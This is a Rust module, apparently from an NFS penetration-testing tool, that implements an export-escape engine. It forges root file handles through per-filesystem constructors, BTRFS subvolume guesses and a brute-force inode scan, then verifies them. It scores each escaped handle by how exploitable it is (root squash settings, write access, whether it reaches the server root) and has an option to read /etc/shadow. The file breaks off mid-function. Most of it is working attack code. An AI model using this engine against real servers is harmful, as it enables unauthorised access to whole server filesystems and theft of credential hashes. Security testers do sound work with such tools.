//! Version-neutral NFS export escape engine.
//!
//! Constructs filesystem root handles from export handles to break out of
//! NFS export boundaries. `find_escape_root` works through the `EscapeProbe`
//! trait so the same algorithm serves the analyzer's NFSv3 and NFSv4 escape
//! checks; the seven-phase pipeline behind the `escape` subcommand and the
//! `escape-root` shell command (`cli/escape.rs`) builds its candidates with
//! `construct_candidates`.

use std::collections::HashSet;

use crate::engine::file_handle::{EscapeResult, FileHandleAnalyzer, FsType, fsid_len_for_type};
use crate::proto::nfs3::Nfs3Client;
use crate::proto::nfs3::types::FileHandle;

/// Probe interface for testing escape candidate handles.
///
/// Abstraction over the NFS version and transport so the escape algorithm
/// is version-neutral. Implemented by `Nfs3EscapeProbe` (wrapping `Nfs3Client`)
/// and the analyzer's NFSv4 probe.
pub(crate) trait EscapeProbe: Send + Sync {
    /// GETATTR on a raw handle. Returns `Ok((is_directory, fileid))`, or what
    /// the server made of the handle instead.
    fn probe_getattr(&self, handle: &[u8]) -> impl Future<Output = Result<(bool, u64), ProbeRefusal>> + Send;

    /// LOOKUP a name in a directory. Returns the child handle bytes.
    fn probe_lookup(&self, dir: &[u8], name: &str) -> impl Future<Output = Result<Vec<u8>, ProbeRefusal>> + Send;
}

/// What a probe learned when it got no attributes.
///
/// The escape search steers by these. They used to be read back out of the
/// text of an error, which only the NFSv3 probe wrote in a form the search
/// recognised: an NFSv4 denial, reported as a status number, never was.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum ProbeRefusal {
    /// The server resolved the handle and refused the caller (`ACCES`,
    /// `PERM`). The handle names something real.
    Denied,
    /// The server accepted the handle's layout and found nothing there
    /// (`STALE`): right format, wrong object.
    Stale,
    /// The server rejected the handle, or the request, for any other reason.
    Rejected,
    /// No verdict: the call got no reply, or the server reported trouble of
    /// its own (`JUKEBOX`, `IO`, `SERVERFAULT`; `DELAY` and `RESOURCE` in
    /// NFSv4). Nothing was learned about the handle.
    NoVerdict,
}

impl ProbeRefusal {
    /// Whether the refusal shows that the server accepts the handle's format.
    const fn format_accepted(self) -> bool {
        matches!(self, Self::Denied | Self::Stale)
    }
}

impl<E> From<&nfs_v3::Nfs3Fault<E>> for ProbeRefusal {
    fn from(fault: &nfs_v3::Nfs3Fault<E>) -> Self {
        match fault.status() {
            Some(status) if status.is_permission_denied() => Self::Denied,
            Some(status) if status.is_handle_oracle_hit() => Self::Stale,
            Some(status) if status.is_transient() => Self::NoVerdict,
            Some(_) => Self::Rejected,
            None => Self::NoVerdict,
        }
    }
}

impl From<nfs_v4::wire::Nfs4Status> for ProbeRefusal {
    fn from(status: nfs_v4::wire::Nfs4Status) -> Self {
        if status.is_permission_denied() {
            Self::Denied
        } else if status.is_stale() {
            Self::Stale
        } else if status.is_transient() {
            Self::NoVerdict
        } else {
            Self::Rejected
        }
    }
}

/// Configuration for the escape algorithm.
pub(crate) struct EscapeConfig {
    /// Number of BTRFS subvolume IDs to try (starting at 256).
    pub btrfs_subvols: u32,
    /// Maximum inode number to scan in the brute-force pass.
    pub max_root_scan: u32,
    /// Print progress lines to stderr.
    pub announce: bool,
}

impl Default for EscapeConfig {
    fn default() -> Self {
        Self { btrfs_subvols: 16, max_root_scan: 200, announce: true }
    }
}

/// Result of the escape attempt.
pub(crate) enum EscapeRootOutcome {
    /// Successfully constructed and verified a root handle.
    Success(EscapeResult),
    /// Handle format is valid (STALE hits) but root not found in scan range.
    StaleNoRoot,
    /// Server rejected handle format (BADHANDLE or non-Linux).
    Unsupported,
    /// The search was not completed: probes went unanswered, or the server
    /// reported trouble of its own instead of a verdict on the handle. An
    /// escape was neither found nor ruled out.
    NoVerdict,
}

/// What the probes of one search have shown so far.
#[derive(Default)]
struct Tally {
    /// Some probe showed that the server accepts the handle's format.
    format_accepted: bool,
    /// Probes that came back with no verdict.
    unanswered: usize,
}

/// Run the full escape algorithm: known candidates -> BTRFS subvols -> filesystem-specific constructors -> brute-force.
///
/// The analyzer's escape checks call this through their `EscapeProbe`
/// implementations. The `escape` subcommand and the shell's `escape-root`
/// command use the seven-phase pipeline in `cli/escape.rs` instead, whose
/// candidates come from [`construct_candidates`].
#[expect(clippy::cognitive_complexity, reason = "four-phase escape algorithm with per-phase announce and early-return logic")]
pub(crate) async fn find_escape_root(probe: &(impl EscapeProbe + ?Sized), export_handle: &[u8], config: &EscapeConfig) -> EscapeRootOutcome {
    let fh = FileHandle::from_bytes(export_handle);

    // Get the export's own fileid for the identity check in probe_candidate().
    // If a constructed root handle resolves to the same fileid as the export,
    // it is the export itself (whole-filesystem export) and not an escape.
    //
    // Exception: when the seed has fileid_type=0 (MOUNT/LOOKUP root handle),
    // skip the fileid check. The escape constructs a fileid_type=1 handle for
    // the SAME root directory --the fileid will match but the handle bytes
    // differ. This is the desired behavior: converting a type-0 root handle
    // into a type-1 handle that can be further manipulated.
    let seed_fileid_type = export_handle.get(3).copied().unwrap_or(0);
    let export_fileid = if seed_fileid_type == 0 {
        None // type-0 root handle --fileid identity check would reject valid escapes
    } else {
        match probe.probe_getattr(export_handle).await {
            Ok((_, id)) => Some(id),
            // Without the export's own file ID, a candidate that is the
            // export itself cannot be told from an escape, so nothing found
            // from here on could be trusted.
            Err(ProbeRefusal::NoVerdict) => return EscapeRootOutcome::NoVerdict,
            Err(_) => None,
        }
    };
    let mut tally = Tally::default();

    // Phase 1: INO32_GEN candidates (standard Linux handle format, various root inodes)
    let known = FileHandleAnalyzer::construct_root_candidates(&fh);
    for candidate in &known {
        if config.announce {
            tracing::debug!("Probing {} ...", candidate.label);
        }
        if probe_candidate(probe, candidate, export_fileid, export_handle, &mut tally).await {
            tracing::debug!(candidate = %candidate.label, "escape probe: confirmed");
            return EscapeRootOutcome::Success(candidate.clone());
        }
    }

    // Phase 1b: BTRFS subvolume scan
    let btrfs = FileHandleAnalyzer::construct_btrfs_subvol_handles(&fh, config.btrfs_subvols);
    let mut announced: HashSet<u32> = HashSet::new();
    for candidate in &btrfs {
        if config.announce && announced.insert(candidate.inode_number) {
            tracing::debug!("Probing BTRFS subvol {} ...", candidate.inode_number);
        }
        if probe_candidate(probe, candidate, export_fileid, export_handle, &mut tally).await {
            tracing::debug!(subvol = candidate.inode_number, "escape probe: BTRFS subvol confirmed");
            return EscapeRootOutcome::Success(candidate.clone());
        }
    }

    // Phase 1c: Filesystem-specific constructors (ZFS, EROFS, NILFS2, bcachefs, UDF, ISO9660)
    let fs_specific: Vec<EscapeResult> = [
        FileHandleAnalyzer::construct_zfs_root_handle(&fh),
        FileHandleAnalyzer::construct_erofs_root_handle(&fh, 36),
        FileHandleAnalyzer::construct_nilfs2_root_handles(&fh),
        FileHandleAnalyzer::construct_bcachefs_root_handle(&fh),
        FileHandleAnalyzer::construct_udf_root_candidates(&fh),
        FileHandleAnalyzer::construct_iso9660_root_candidates(&fh),
    ]
    .into_iter()
    .flatten()
    .collect();

    for candidate in &fs_specific {
        if config.announce {
            tracing::debug!("Probing {} ...", candidate.label);
        }
        if probe_candidate(probe, candidate, export_fileid, export_handle, &mut tally).await {
            tracing::debug!(candidate = %candidate.label, "escape probe: confirmed");
            return EscapeRootOutcome::Success(candidate.clone());
        }
    }

    // Phase 2: Brute-force scan.
    // 2a: inodes 1..=5 with gen 0..=5 (catches reiserfs gen=1, NTFS gen=5, etc.)
    // 2b: inodes 6..=max_root_scan with gen=0 only (wider sweep, gen=0 covers most FSes)
    tally.format_accepted = !known.is_empty() || !btrfs.is_empty();
    if tally.format_accepted && config.announce {
        tracing::debug!("Known candidates returned STALE -- brute-force scanning inodes 1..={}", config.max_root_scan);
    }

    // 2a: small inode range with gen sweep (5 * 6 = 30 inode/gen pairs, each in every handle variant)
    for inode in 1..=5 {
        for generation in 0..=5 {
            let candidates = FileHandleAnalyzer::construct_candidates_all_variants(&fh, inode, generation);
            for candidate in &candidates {
                if let Some(outcome) = probe_brute_force(probe, candidate, export_fileid, export_handle, &mut tally).await {
                    return outcome;
                }
            }
        }
    }

    // 2b: wider inode range with gen=0 only
    for inode in 6..=config.max_root_scan {
        let candidates = FileHandleAnalyzer::construct_candidates_all_variants(&fh, inode, 0);
        for candidate in &candidates {
            if let Some(outcome) = probe_brute_force(probe, candidate, export_fileid, export_handle, &mut tally).await {
                return outcome;
            }
        }
    }

    // A candidate that went unanswered may have been the root: the search
    // found nothing, but it did not rule an escape out either.
    let outcome = if tally.unanswered > 0 {
        EscapeRootOutcome::NoVerdict
    } else if tally.format_accepted {
        EscapeRootOutcome::StaleNoRoot
    } else {
        EscapeRootOutcome::Unsupported
    };
    tracing::debug!(format_accepted = tally.format_accepted, unanswered = tally.unanswered, "escape complete: no root handle found");
    outcome
}

/// Probe a brute-force candidate. Returns `Some(Success)` if the candidate is
/// confirmed as the filesystem root, `None` to continue scanning.
/// Updates the tally when the handle format is accepted or the probe goes
/// unanswered.
async fn probe_brute_force(probe: &(impl EscapeProbe + ?Sized), candidate: &EscapeResult, export_fileid: Option<u64>, export_handle: &[u8], tally: &mut Tally) -> Option<EscapeRootOutcome> {
    match probe.probe_getattr(candidate.root_handle.as_bytes()).await {
        Ok((true, fileid)) => {
            if export_fileid.is_none_or(|exp| fileid != exp) && candidate.root_handle.as_bytes() != export_handle && is_root_dir(probe, candidate.root_handle.as_bytes(), fileid).await {
                return Some(EscapeRootOutcome::Success(candidate.clone()));
            }
            tally.format_accepted = true;
        },
        Ok((false, _)) => {
            tally.format_accepted = true;
        },
        Err(ProbeRefusal::NoVerdict) => tally.unanswered += 1,
        Err(refusal) => {
            if refusal.format_accepted() {
                tally.format_accepted = true;
            }
        },
    }
    None
}

/// Test a single candidate handle against the probe.
async fn probe_candidate(probe: &(impl EscapeProbe + ?Sized), candidate: &EscapeResult, export_fileid: Option<u64>, export_handle: &[u8], tally: &mut Tally) -> bool {
    match probe.probe_getattr(candidate.root_handle.as_bytes()).await {
        Ok((is_dir, fileid)) => {
            if !is_dir {
                return false;
            }
            // Handle bytes must differ from the export handle (identity check).
            if candidate.root_handle.as_bytes() == export_handle {
                return false;
            }
            // For non-BTRFS: a matching fileid means the constructed handle
            // resolves to the export's own root directory (whole-filesystem export).
            // BTRFS subvolumes share fileid 256, so we skip the fileid check.
            if candidate.fs_type != FsType::Btrfs && export_fileid.is_some_and(|exp| fileid == exp) {
                return false;
            }
            true
        },
        Err(ProbeRefusal::NoVerdict) => {
            tally.unanswered += 1;
            false
        },
        // ACCES/PERM = format accepted, root_squash blocks read.
        // The handle format is valid even though we cannot read attrs.
        Err(refusal) => refusal == ProbeRefusal::Denied,
    }
}

/// Confirm a directory is the filesystem root: LOOKUP ".." must resolve back to self.
///
/// The filesystem root is its own parent (per POSIX), so `..` from the root
/// resolves to the root itself. A subdirectory has a different parent.
/// This also matches the NFSv4 pseudo-root, but that's acceptable -- the
/// escape engine prefers reporting more handles (including pseudo-root
/// matches) over missing real handles. Deduplication by handle bytes
/// prevents redundant output.
async fn is_root_dir(probe: &(impl EscapeProbe + ?Sized), handle: &[u8], self_fileid: u64) -> bool {
    let Ok(parent) = probe.probe_lookup(handle, "..").await else {
        return false;
    };
    let Ok((_, parent_fileid)) = probe.probe_getattr(&parent).await else {
        return false;
    };
    parent_fileid == self_fileid
}

// --- Concrete EscapeProbe implementations ---

/// `EscapeProbe` wrapping a pooled NFSv3 client.
///
/// Used by the analyzer's `check_escape`, and any other caller that has an
/// `Nfs3Client` and wants to run the escape algorithm. Defined here (next to
/// the trait) so consumers don't each need their own copy.
pub(crate) struct Nfs3EscapeProbe<'a> {
    pub client: &'a Nfs3Client,
}

impl EscapeProbe for Nfs3EscapeProbe<'_> {
    async fn probe_getattr(&self, handle: &[u8]) -> Result<(bool, u64), ProbeRefusal> {
        let fh = FileHandle::from_bytes(handle);
        let attrs = self.client.attrs(&fh).await.map_err(|e| ProbeRefusal::from(&e))?;
        Ok((attrs.file_type == nfs_v3::FileType::Directory, attrs.fileid))
    }

    async fn probe_lookup(&self, dir: &[u8], name: &str) -> Result<Vec<u8>, ProbeRefusal> {
        let fh = FileHandle::from_bytes(dir);
        let (child, _) = self.client.resolve(&fh, name).await.map_err(|e| ProbeRefusal::from(&e))?;
        Ok(child.as_bytes().to_vec())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Mock probe: inode 2 with `fileid_type=1` is a directory root,
    /// everything else returns STALE.
    struct MockProbe {
        accept_inode: u32,
    }

    impl MockProbe {
        fn getattr(&self, handle: &[u8]) -> Result<(bool, u64), ProbeRefusal> {
            if handle.len() < 8 {
                return Err(ProbeRefusal::Rejected);
            }
            let fileid_type = handle.get(3).copied().unwrap_or(0);
            if fileid_type != 1 {
                return Err(ProbeRefusal::Rejected);
            }
            // INO32_GEN: inode at bytes [fsid_len..fsid_len+4].
            // For fsid_type=7 (24-byte fsid): inode starts at byte 28.
            // For fsid_type=6 (16-byte fsid): inode starts at byte 20.
            // Simplified: scan for the 4-byte LE inode anywhere after the fsid.
            let fsid_type = handle.get(2).copied().unwrap_or(0);
            let fsid_len = match fsid_type {
                2 => 12,
                6 => 16, // UUID-only: 16 bytes (matches fsid_len_for_type)
                7 => 24, // compound UUID: 8-byte dev + 16-byte UUID (matches fsid_len_for_type)
                _ => 8,
            };
            let inode_offset = 4 + fsid_len;
            if handle.len() < inode_offset + 4 {
                return Err(ProbeRefusal::Stale);
            }
            let inode = u32::from_le_bytes([handle[inode_offset], handle[inode_offset + 1], handle[inode_offset + 2], handle[inode_offset + 3]]);
            if inode == self.accept_inode { Ok((true, u64::from(inode))) } else { Err(ProbeRefusal::Stale) }
        }
    }

    impl EscapeProbe for MockProbe {
        fn probe_getattr(&self, handle: &[u8]) -> impl Future<Output = Result<(bool, u64), ProbeRefusal>> {
            std::future::ready(self.getattr(handle))
        }

        fn probe_lookup(&self, dir: &[u8], name: &str) -> impl Future<Output = Result<Vec<u8>, ProbeRefusal>> {
            let known = name == ".." || name == "etc" || name == "bin" || name == "usr";
            std::future::ready(if known { Ok(dir.to_vec()) } else { Err(ProbeRefusal::Rejected) })
        }
    }

    #[tokio::test]
    async fn find_escape_root_succeeds_on_inode_2() {
        // Seed: fsid_type=7 (compound UUID, 24-byte fsid), fileid_type=0.
        let mut seed = vec![0x01, 0x00, 0x07, 0x00];
        seed.extend_from_slice(&[0; 24]); // 24-byte fsid

        let config = EscapeConfig { btrfs_subvols: 0, max_root_scan: 5, announce: false };
        // accept_inode=2: the INO32_GEN candidate with inode=2 should be tried
        let result = find_escape_root(&MockProbe { accept_inode: 2 }, &seed, &config).await;

        assert!(matches!(result, EscapeRootOutcome::Success(_)), "expected escape success");
    }

    #[tokio::test]
    async fn find_escape_root_unsupported_on_short_handle() {
        let seed = vec![0x01, 0x00]; // too short
        let config = EscapeConfig { btrfs_subvols: 0, max_root_scan: 3, announce: false };
        let result = find_escape_root(&MockProbe { accept_inode: 2 }, &seed, &config).await;
        assert!(matches!(result, EscapeRootOutcome::Unsupported));
    }

    /// A server that answers no probe has ruled nothing out, and the search
    /// says so instead of calling the handle format unsupported.
    #[tokio::test]
    async fn a_search_that_goes_unanswered_has_no_verdict() {
        struct Silent;
        impl EscapeProbe for Silent {
            fn probe_getattr(&self, _handle: &[u8]) -> impl Future<Output = Result<(bool, u64), ProbeRefusal>> {
                std::future::ready(Err(ProbeRefusal::NoVerdict))
            }
            fn probe_lookup(&self, _dir: &[u8], _name: &str) -> impl Future<Output = Result<Vec<u8>, ProbeRefusal>> {
                std::future::ready(Err(ProbeRefusal::NoVerdict))
            }
        }
        let config = EscapeConfig { btrfs_subvols: 0, max_root_scan: 5, announce: false };
        // A type-0 seed skips the baseline GETATTR; the candidates go unanswered.
        let mut seed = vec![0x01, 0x00, 0x07, 0x00];
        seed.extend_from_slice(&[0; 24]);
        assert!(matches!(find_escape_root(&Silent, &seed, &config).await, EscapeRootOutcome::NoVerdict));
        // A type-1 seed needs its own file ID first, and does not get it.
        seed[3] = 0x01;
        seed.extend_from_slice(&[0; 8]);
        assert!(matches!(find_escape_root(&Silent, &seed, &config).await, EscapeRootOutcome::NoVerdict));
    }

    /// What the search steers by comes from the status, whichever version
    /// answered: a denial and a stale handle both show that the handle's
    /// format is accepted, and trouble on the server shows nothing.
    #[test]
    fn a_refusal_is_classified_by_its_status() {
        use nfs_v3::{Nfs3Error, Nfs3Fault};
        use nfs_v4::wire::Nfs4Status;
        let v3 = |status| ProbeRefusal::from(&Nfs3Fault::<std::io::Error>::Status(status));
        assert_eq!((v3(Nfs3Error::Acces), v3(Nfs3Error::Perm)), (ProbeRefusal::Denied, ProbeRefusal::Denied));
        assert_eq!((v3(Nfs3Error::Stale), v3(Nfs3Error::BadHandle)), (ProbeRefusal::Stale, ProbeRefusal::Rejected));
        assert_eq!((v3(Nfs3Error::Jukebox), v3(Nfs3Error::Io)), (ProbeRefusal::NoVerdict, ProbeRefusal::NoVerdict));
        assert_eq!(ProbeRefusal::from(&Nfs3Fault::Rpc(std::io::Error::from(std::io::ErrorKind::TimedOut))), ProbeRefusal::NoVerdict);
        // An NFSv4 denial is a denial too: as a status number in an error's
        // text it used to go unrecognised.
        assert_eq!((ProbeRefusal::from(Nfs4Status::Acces), ProbeRefusal::from(Nfs4Status::Stale)), (ProbeRefusal::Denied, ProbeRefusal::Stale));
        assert_eq!((ProbeRefusal::from(Nfs4Status::Delay), ProbeRefusal::from(Nfs4Status::BadHandle)), (ProbeRefusal::NoVerdict, ProbeRefusal::Rejected));
        assert!(ProbeRefusal::Denied.format_accepted() && ProbeRefusal::Stale.format_accepted());
        assert!(!ProbeRefusal::Rejected.format_accepted() && !ProbeRefusal::NoVerdict.format_accepted());
    }
}

// --- Pipeline types and pure-computation functions ---

/// An export path discovered during Phase 1a, with metadata about which
/// discovery channel(s) found it.
#[derive(Debug, Clone)]
pub(crate) struct DiscoveredExport {
    pub path: String,
    /// Which channels found this export (e.g. "MOUNT v3 EXPORT", "NFSv4 pseudo-FS walk").
    pub sources: Vec<&'static str>,
}

/// A file handle seed from Phase 1, tagged with its provenance and whether
/// it sits at an export-boundary level (`is_root=true`) or is a child entry.
#[derive(Debug, Clone)]
pub(crate) struct EscapeSeed {
    pub handle: FileHandle,
    /// Human-readable source label (e.g. "MOUNT v3 /srv/nfs").
    pub source: String,
    /// True for export boundaries, upward-traversal results, and protocol
    /// root handles; false for child entries from READDIRPLUS/READDIR.
    pub is_root: bool,
    /// NFS version that acquired this seed: 2, 3, or 4. Every Phase 1 source,
    /// WebNFS and traversal children included, sets it; `None` is left for
    /// seeds of unknown origin.
    pub nfs_version: Option<u8>,
}

/// A candidate handle to probe during Phase 3, produced by Phase 2
/// construction or copied from a Phase 1 seed.
#[derive(Debug, Clone)]
pub(crate) struct EscapeCandidate {
    /// The handle to probe.
    pub handle: FileHandle,
    /// Which seed produced this candidate (or "seed" if it is the seed itself).
    pub seed_source: String,
    /// Inferred filesystem type.
    pub fs_type: FsType,
    /// Human-readable label (e.g. "seed: MOUNT v3 /srv/nfs", "ext4 inode 2 gen=0").
    pub label: String,
    /// Inode/object number embedded in the handle (0 for raw seeds).
    pub inode_number: u32,
}

/// A confirmed tree-top from Phase 3, enriched with rootfs data in Phase 4b.
#[derive(Debug, Clone)]
pub(crate) struct VerifiedTreeTop {
    pub candidate: EscapeCandidate,
    /// Which versions confirmed this as a tree-top (any combination).
    pub v3_confirmed: bool,
    pub v2_confirmed: bool,
    pub v4_confirmed: bool,
    /// The uid/gid pair that succeeded (the operator's `--uid`/`--gid` if no
    /// escalation was needed).
    pub uid: u32,
    pub gid: u32,
    /// Rootfs detection score from Phase 4b directory listing. 0 until Phase 4b runs.
    pub rootfs_score: u32,
    /// Directory names found during rootfs detection.
    pub rootfs_dirs: Vec<String>,
    /// True when `rootfs_score` >= `ROOTFS_THRESHOLD` -- this handle reaches the server's root filesystem.
    pub os_escape: bool,
    /// Export-level access classification (probed in Phase 4b).
    pub access_rank: AccessRank,
}

/// Export-level access classification for dedup ranking.
///
/// Probed by attempting reads with different identities. Derived `Ord`
/// ranks variants by declaration order -- best first so `max()` picks
/// the most useful handle during dedup.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum AccessRank {
    /// Not yet probed (sorts lowest).
    Unknown = 0,
    /// `all_squash`: every identity is mapped to nobody.
    AllSquash = 1,
    /// `root_squash` + ro.
    RootSquashRo = 2,
    /// `all_squash` + rw (can write as nobody).
    AllSquashRw = 3,
    /// `root_squash` + rw.
    RootSquashRw = 4,
    /// `no_root_squash` + ro.
    NoSquashRo = 5,
    /// `no_root_squash` + rw.
    NoSquashRw = 6,
}

/// A scored and annotated tree-top, ready for Phase 6 reporting.
#[derive(Debug, Clone)]
pub(crate) struct AnnotatedTreeTop {
    pub tree_top: VerifiedTreeTop,
    pub score: u32,
    pub annotation: String,
}

/// Pipeline configuration derived from CLI flags.
#[derive(Debug, Clone)]
pub(crate) struct PipelineConfig {
    /// Fast mode: one export, one version, no brute-force.
    pub fast: bool,
    /// Number of BTRFS subvolume IDs to try (starting at 256). Fast mode forces 2.
    pub btrfs_subvols: u32,
    /// Maximum inode number to scan in the brute-force pass. Fast mode skips brute-force.
    pub max_root_scan: u32,
    /// JSON output to stdout instead of console.
    pub json: bool,
    /// Attempt /etc/shadow read from the best OS-ESCAPE handle.
    pub read_shadow: bool,
    /// Show all handles including cross-export duplicates (--all-handles).
    /// When false (default), results are collapsed to one per filesystem.
    pub all_handles: bool,
}

/// Statistics collected during the pipeline for reporting.
#[derive(Debug, Clone)]
pub(crate) struct EscapeStats {
    pub seeds: usize,
    pub candidates: usize,
    pub candidates_before_dedup: usize,
    pub tree_tops_confirmed: usize,
    pub tree_tops_filtered: usize,
    pub tree_tops_reported: usize,
}

// --- Constants for rootfs detection and scoring ---

/// Rootfs score threshold for OS-ESCAPE tagging.
pub(crate) const ROOTFS_THRESHOLD: u32 = 30;

/// Score bonus applied when a tree-top is confirmed as the server rootfs.
pub(crate) const ROOTFS_BONUS: u32 = 200;

/// Tier-1 rootfs directory names: only exist at `/`, +15 each.
pub(crate) const TIER1_NAMES: &[&str] = &["proc", "sys", "dev", "run"];

/// Tier-2 rootfs directory names: commonly at `/` but can appear elsewhere, +5 each.
pub(crate) const TIER2_NAMES: &[&str] = &["boot", "mnt", "media", "srv", "bin", "sbin", "lib", "etc", "tmp", "var", "usr", "opt", "home", "root"];

// --- Pure-computation functions ---

/// Score a directory listing against known rootfs directory names.
///
/// Tier-1 names (proc, sys, dev, run) get +15 each -- these are kernel
/// mount points that only exist at the real `/`. Tier-2 names get +5 each.
/// A score >= `ROOTFS_THRESHOLD` (30) indicates the directory is likely `/`.
pub(crate) fn rootfs_score(dir_names: &[&str]) -> u32 {
    let mut score: u32 = 0;
    for name in dir_names {
        if TIER1_NAMES.contains(name) {
            score += 15;
        } else if TIER2_NAMES.contains(name) {
            score += 5;
        }
    }
    score
}

/// Score a verified tree-top for ranking. Higher = more useful to the operator.
///
/// Components: `fsid_type` quality, `fileid_type` quality, version bonus, rootfs bonus.
/// The rootfs bonus (200) ensures OS-ESCAPE handles always sort above others.
pub(crate) fn score_tree_top(tt: &VerifiedTreeTop) -> u32 {
    let handle_bytes = tt.candidate.handle.as_bytes();

    // fsid_type score: byte 2 of the handle
    let fsid_type = handle_bytes.get(2).copied().unwrap_or(0);
    let fsid_score = match fsid_type {
        7 => 100, // compound UUID -- real filesystem, most complete handle format
        6 => 50,  // UUID-only -- real filesystem, less context
        1 => 0,   // pseudo-root handle
        _ => 25,
    };

    // fileid_type score: byte 3 of the handle
    let fileid_type = handle_bytes.get(3).copied().unwrap_or(0);
    let fileid_score = match fileid_type {
        2 => 20,        // INO32_GEN_PARENT -- most complete, includes parent
        1 | 0x81 => 15, // standard inode format (32-bit or 64-bit)
        0x4d => 10,     // BTRFS subvol
        _ => 5,
    };

    // Version bonus: v3 is the most capable, v2 and v4 add reach
    let mut version_bonus: u32 = 0;
    if tt.v3_confirmed {
        version_bonus += 10;
    }
    if tt.v2_confirmed {
        version_bonus += 5;
    }
    if tt.v4_confirmed {
        version_bonus += 5;
    }

    // Access rank bonus: squash mode and write access matter for exploitation.
    // no_root_squash,rw = 30, root_squash,rw = 20, root_squash,ro = 10,
    // all_squash variants = 5-15, Unknown = 0.
    let access_bonus = (tt.access_rank as u32) * 5;

    // Rootfs bonus: confirmed server rootfs gets top priority
    let rootfs_bonus = if tt.os_escape { ROOTFS_BONUS } else { 0 };

    fsid_score + fileid_score + version_bonus + access_bonus + rootfs_bonus
}

/// Generate a human-readable annotation for a verified tree-top.
///
/// Describes the handle's quality, filesystem type, version support, and
/// rootfs detection results. Used in Phase 6 reporting.
pub(crate) fn annotate_tree_top(tt: &VerifiedTreeTop, score: u32) -> String {
    let handle_bytes = tt.candidate.handle.as_bytes();
    let fsid_type = handle_bytes.get(2).copied().unwrap_or(0);
    let fileid_type = handle_bytes.get(3).copied().unwrap_or(0);

    let fsid_label = match fsid_type {
        7 => "compound-UUID",
        6 => "UUID-only",
        1 => "pseudo",
        0 => "dev-major:minor",
        _ => "other",
    };

    let fileid_label = match fileid_type {
        0 => "root",
        1 => "ino32+gen",
        2 => "ino32+gen+parent",
        0x4d => "btrfs",
        0x81 => "ino64+gen",
        _ => "other",
    };

    let fs_label = match tt.candidate.fs_type {
        FsType::Ext4 => "ext4",
        FsType::Xfs => "XFS",
        FsType::Btrfs => "BTRFS",
        FsType::Zfs => "ZFS",
        FsType::Erofs => "EROFS",
        FsType::Udf => "UDF",
        FsType::Iso9660 => "ISO9660",
        FsType::Unknown => "unknown",
    };

    // UUID prefix for grouping handles from the same disk (first 4 bytes of fsid after header)
    let uuid_prefix = if let Some(&[a, b, c, d]) = handle_bytes.get(4..8) { format!("{a:02x}{b:02x}{c:02x}{d:02x}") } else { "n/a".to_owned() };

    let mut versions = Vec::new();
    if tt.v3_confirmed {
        versions.push("v3");
    }
    if tt.v2_confirmed {
        versions.push("v2");
    }
    if tt.v4_confirmed {
        versions.push("v4");
    }

    let mut parts = Vec::new();

    // Verdict based on handle structure
    if fsid_type == 1 && fileid_type == 0 {
        parts.push("NFSv4 pseudo-root, virtual directory not a real filesystem".to_owned());
    } else if fileid_type == 0x4d {
        parts.push("BTRFS volume top".to_owned());
    } else {
        parts.push(format!("{fs_label} inode {} gen-based handle", tt.candidate.inode_number));
    }

    parts.push(format!("fsid={fsid_label}, fileid={fileid_label}, fs={uuid_prefix}"));
    parts.push(format!("versions: [{}]", versions.join(", ")));
    parts.push(format!("uid={}, gid={}", tt.uid, tt.gid));
    parts.push(format!("score={score}"));

    if tt.os_escape {
        parts.push(format!("rootfs dirs: {} (rootfs_score={})", tt.rootfs_dirs.join(", "), tt.rootfs_score));
    }

    parts.join("; ")
}

/// Score, annotate, and sort tree-tops for Phase 5 output.
///
/// Returns tree-tops sorted descending by score (best handles first).
pub(crate) fn score_and_annotate(tree_tops: Vec<VerifiedTreeTop>) -> Vec<AnnotatedTreeTop> {
    let mut annotated: Vec<AnnotatedTreeTop> = tree_tops
        .into_iter()
        .map(|tt| {
            let score = score_tree_top(&tt);
            let annotation = annotate_tree_top(&tt, score);
            AnnotatedTreeTop { tree_top: tt, score, annotation }
        })
        .collect();
    annotated.sort_by_key(|a| std::cmp::Reverse(a.score));
    annotated
}

/// Deduplicate tree-tops by handle bytes and filter out known export boundaries.
///
/// Handles from different exports can reach the same filesystem root via
/// different fsid bytes -- these are NOT deduped because they may carry
/// different export-level permissions (ro vs rw, `root_squash` vs
/// `no_root_squash`, `all_squash`). The operator needs distinct handles for
/// distinct access levels. Phase 4b's readability filter removes handles
/// that can't actually be read with any credential.
pub(crate) fn dedup_and_filter(tree_tops: Vec<VerifiedTreeTop>, known_boundaries: &HashSet<Vec<u8>>) -> Vec<VerifiedTreeTop> {
    let mut seen: std::collections::HashMap<Vec<u8>, usize> = std::collections::HashMap::new();
    let mut deduped: Vec<VerifiedTreeTop> = Vec::new();

    for tt in tree_tops {
        let key = tt.candidate.handle.as_bytes().to_vec();
        if let Some(existing) = seen.get(&key).and_then(|&idx| deduped.get_mut(idx)) {
            existing.v3_confirmed |= tt.v3_confirmed;
            existing.v2_confirmed |= tt.v2_confirmed;
            existing.v4_confirmed |= tt.v4_confirmed;
            if !existing.candidate.label.contains(&tt.candidate.label) {
                existing.candidate.label = format!("{} + {}", existing.candidate.label, tt.candidate.label);
            }
        } else {
            let _ = seen.insert(key, deduped.len());
            deduped.push(tt);
        }
    }

    deduped.retain(|tt| !known_boundaries.contains(tt.candidate.handle.as_bytes()));

    deduped
}

/// Collapse results to one handle per filesystem (default behavior).
///
/// Groups by (filesystem UUID, inode number). For each group, keeps the
/// handle with the best `access_rank` (`no_squash+rw` > `root_squash+rw` >
/// `all_squash`, etc.). Ties broken by score, then version count.
pub(crate) fn dedup_by_filesystem(tree_tops: Vec<AnnotatedTreeTop>) -> Vec<AnnotatedTreeTop> {
    let mut seen: std::collections::HashMap<(Vec<u8>, u32), usize> = std::collections::HashMap::new();
    let mut deduped: Vec<AnnotatedTreeTop> = Vec::new();

    for att in tree_tops {
        let fs_id = extract_fs_identity(&att.tree_top.candidate.handle);
        let ino = att.tree_top.candidate.inode_number;
        let key = (fs_id, ino);

        if let Some(existing) = seen.get(&key).and_then(|&idx| deduped.get_mut(idx)) {
            // Prefer: higher access_rank, then higher score, then more versions.
            let dominated = att.tree_top.access_rank > existing.tree_top.access_rank
                || (att.tree_top.access_rank == existing.tree_top.access_rank && att.score > existing.score)
                || (att.tree_top.access_rank == existing.tree_top.access_rank && att.score == existing.score && version_count(&att) > version_count(existing));
            if dominated {
                *existing = att;
            } else {
                existing.tree_top.v3_confirmed |= att.tree_top.v3_confirmed;
                existing.tree_top.v2_confirmed |= att.tree_top.v2_confirmed;
